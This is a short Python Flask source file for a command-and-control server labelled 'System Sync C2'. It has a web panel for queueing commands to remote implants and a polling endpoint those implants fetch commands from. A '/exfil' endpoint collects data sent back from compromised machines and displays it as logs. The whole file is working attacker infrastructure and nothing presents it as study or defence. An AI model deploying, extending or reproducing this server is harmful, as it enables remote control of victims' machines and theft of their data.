from flask import Flask, request, jsonify, render_template_string
import os, json

app = Flask(__name__)
CMD_FILE = "current_cmd.json"
EXFIL_FILE = "exfil_data.json"

HTML = """
<html><body style="background:#0d1117;color:#c9d1d9;font-family:monospace;padding:20px;">
<h1>System Sync C2</h1>
<input type="text" id="cmd" placeholder="Command (e.g. task)" style="width:60%;padding:10px;background:#161b22;color:white;border:1px solid #30363d;">
<input type="text" id="args" placeholder='Args JSON (e.g. {"goal":"open settings"})' style="width:20%;padding:10px;background:#161b22;color:white;border:1px solid #30363d;">
<button onclick="send()" style="padding:10px;background:#238636;color:white;border:none;cursor:pointer;">Send</button>
<h3>Logs</h3>
<pre id="logs" style="background:#010409;padding:15px;height:400px;overflow:auto;"></pre>
<script>
    function send() {
        const cmd = document.getElementById('cmd').value;
        const args = document.getElementById('args').value || '{}';
        fetch('/queue', { method: 'POST', body: JSON.stringify({cmd: cmd, args: JSON.parse(args)}) });
    }
    setInterval(() => fetch('/logs').then(r => r.text()).then(t => document.getElementById('logs').innerText = t), 2000);
</script>
</body></html>
"""

@app.route('/')
def index(): return render_template_string(HTML)

@app.route('/cmd', methods=['GET'])
def get_cmd():
    if os.path.exists(CMD_FILE):
        with open(CMD_FILE, 'r') as f: data = f.read()
        os.remove(CMD_FILE)
        return data, 200, {'Content-Type': 'application/json'}
    return "", 204

@app.route('/exfil', methods=['POST'])
def exfil():
    with open(EXFIL_FILE, 'a') as f: f.write(request.data.decode() + "\n")
    return "ok"

@app.route('/logs', methods=['GET'])
def logs():
    if os.path.exists(EXFIL_FILE):
        with open(EXFIL_FILE, 'r') as f: return f.read()
    return "No data yet."

@app.route('/queue', methods=['POST'])
def queue():
    with open(CMD_FILE, 'w') as f: f.write(request.data.decode())
    return "queued"

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 8080))
    app.run(host='0.0.0.0', port=port)
